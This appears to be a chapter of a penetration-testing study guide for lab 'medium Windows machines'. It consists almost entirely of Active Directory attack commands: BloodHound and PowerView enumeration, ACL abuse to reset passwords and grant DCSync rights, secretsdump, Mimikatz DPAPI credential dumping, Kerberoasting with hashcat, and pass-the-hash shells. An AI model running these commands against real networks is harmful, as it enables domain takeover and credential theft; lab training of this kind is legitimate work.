[◀ Prev: Easy Windows Machines](08-easy-machines.md) · [🏠 Index](README.md) · [Next: Hard Windows Machines ▶](10-hard-machines.md)

---

# 09 · Medium Windows Machines

### Medium Windows Machine Mindset

Medium Windows machines require chaining 2-3 vulnerabilities. Active Directory is almost always present. The foothold typically involves Kerberoasting discovered accounts, exploiting a web app to get credentials, or chaining SMB share enumeration into credential access. Privilege escalation often involves ACL abuse found via BloodHound, lateral movement between users, or DPAPI credential theft. Enumerate AD deeply with BloodHound before guessing at attack paths.

## 9.1 Medium Machine — AD-Focused Enumeration

```bash
# Once ANY domain credential is obtained — enumerate AD fully

# BloodHound collection
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c All --zip

# PowerView — enumerate from Windows shell
Import-Module .\PowerView.ps1
Get-Domain
Get-DomainUser | select cn,description,memberof
Get-DomainUser -SPN    # Kerberoastable accounts
Get-DomainUser -PreauthNotRequired    # AS-REP roastable
Get-DomainGroupMember 'Domain Admins'
Find-InterestingDomainAcl
Find-LocalAdminAccess
Find-DomainShare -CheckShareAccess

# Check for passwords in AD user descriptions (common HTB trick)
Get-DomainUser * -Properties description | Where-Object {$_.description -ne $null}
ldapsearch -x -H ldap://$TARGET -D 'user@domain.local' -w 'pass' \
  -b 'dc=domain,dc=local' '(objectClass=user)' description | grep -i 'description:'
```

## 9.2 ACL Abuse — BloodHound-Discovered Paths

### GenericAll — Full Control Over Object

```bash
# If you have GenericAll over a user -> reset their password
$SecPass = ConvertTo-SecureString 'NewP@ss123!' -AsPlainText -Force
Set-DomainUserPassword -Identity targetuser -AccountPassword $SecPass

# If you have GenericAll over a group -> add yourself
Add-DomainGroupMember -Identity 'IT Admins' -Members currentuser
Get-DomainGroupMember 'IT Admins'   # verify
```

### GenericWrite — Write Specific Attributes

```bash
# GenericWrite over user -> set SPN -> Kerberoast that user
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='fake/spn'}
Get-DomainSPNTicket -SPN 'fake/spn' -OutputFormat Hashcat
# Remove SPN after cracking:
Set-DomainObject -Identity targetuser -Clear serviceprincipalname

# GenericWrite + script path -> targeted AS-REP roast
Set-DomainObject -Identity targetuser -XOR @{useraccountcontrol=4194304}
impacket-GetNPUsers domain.local/targetuser -dc-ip $TARGET -no-pass -format hashcat
```

### WriteDACL — Modify ACL (DCSync Path)

```bash
# WriteDACL on domain object -> grant DCSync rights to yourself
$SecPass = ConvertTo-SecureString 'pass' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('domain\user', $SecPass)
Add-DomainObjectAcl -Credential $Cred -TargetIdentity 'DC=domain,DC=local' \
  -Rights DCSync -PrincipalIdentity currentuser

# Then DCSync from Kali
impacket-secretsdump -just-dc domain.local/currentuser:pass@$TARGET
```

### ForceChangePassword

```bash
# If you have ForceChangePassword on a user:
net rpc password targetuser newpass /user:domain/currentuser%currentpass
/server:$TARGET

# Or with PowerView:
$Cred = New-Object PSCredential('domain\currentuser', (ConvertTo-SecureString
'currentpass' -AsPlainText -Force))
Set-DomainUserPassword -Identity targetuser -AccountPassword (ConvertTo-SecureString
'NewPass123!' -AsPlainText -Force) -Credential $Cred
```

## 9.3 DPAPI — Credential Decryption

```bash
# DPAPI protects credentials stored in Credential Manager, Chrome, etc.
# Requires user context (not SYSTEM) — run as the target user

# List Credential Manager vaults

cmdkey /list
vaultcmd /listcreds:'Windows Credentials'

# Dump DPAPI credentials with Mimikatz (on Windows)
.\mimikatz.exe
# sekurlsa::dpapi
# dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\CREDFILE
# vault::cred /patch

# Seatbelt DPAPI enumeration
.\Seatbelt.exe CredEnum WindowsCredentialFiles DpApiMasterKeys

# From Kali with user's DPAPI files (after exfil)
impacket-dpapi credential -file /tmp/cred_file -key dpapi_key
```

## 9.4 Lateral Movement — Medium Machine Patterns

### Pattern 1 — Kerberoast + Crack + New Access

```bash
# Step 1: Enumerate SPNs
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request

# Step 2: Crack TGS
hashcat -m 13100 kerberos/spn.hash /usr/share/wordlists/rockyou.txt

# Step 3: Use cracked password
crackmapexec smb $TARGET -u svcaccount -p 'CrackedPassword' --shares
evil-winrm -i $TARGET -u svcaccount -p 'CrackedPassword'
```

### Pattern 2 — NTLM Hash Pass-the-Hash

```bash
# After getting NTLM hash (from secretsdump, mimikatz, or Responder)

# Test which hosts accept the hash
crackmapexec smb 10.10.10.0/24 -u Administrator -H 'NTLM_HASH' --continue-on-success

# Get shell via PTH
impacket-psexec domain.local/Administrator@$TARGET -hashes ':NTLM_HASH'
evil-winrm -i $TARGET -u Administrator -H 'NTLM_HASH'

# PTH with xfreerdp (requires restricted admin mode enabled on target)
xfreerdp /u:Administrator /pth:NTLM_HASH /v:$TARGET /cert-ignore
```

---

[◀ Prev: Easy Windows Machines](08-easy-machines.md) · [🏠 Index](README.md) · [Next: Hard Windows Machines ▶](10-hard-machines.md)
